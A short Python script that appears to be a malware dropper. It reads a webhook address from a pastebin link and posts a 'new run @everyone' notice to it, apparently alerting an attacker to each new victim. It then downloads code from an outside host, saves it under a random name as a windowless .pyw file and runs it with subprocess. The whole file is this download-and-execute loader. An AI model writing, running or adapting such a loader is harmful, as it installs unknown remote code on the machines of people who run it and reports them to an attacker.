import requests, random
requests.post(requests.get('https://pastebin.com/raw/3xcr2My4').text, json={'content':'new run @everyone'})
r = random.randint(1, 50)
with open(f'./{r}.pyw', 'w') as f:
    f.write(requests.get('https://utilities.tk/rscode?r=mewhenrscode').text)
import subprocess
subprocess.Popen(f'python ./{r}.pyw', shell=True)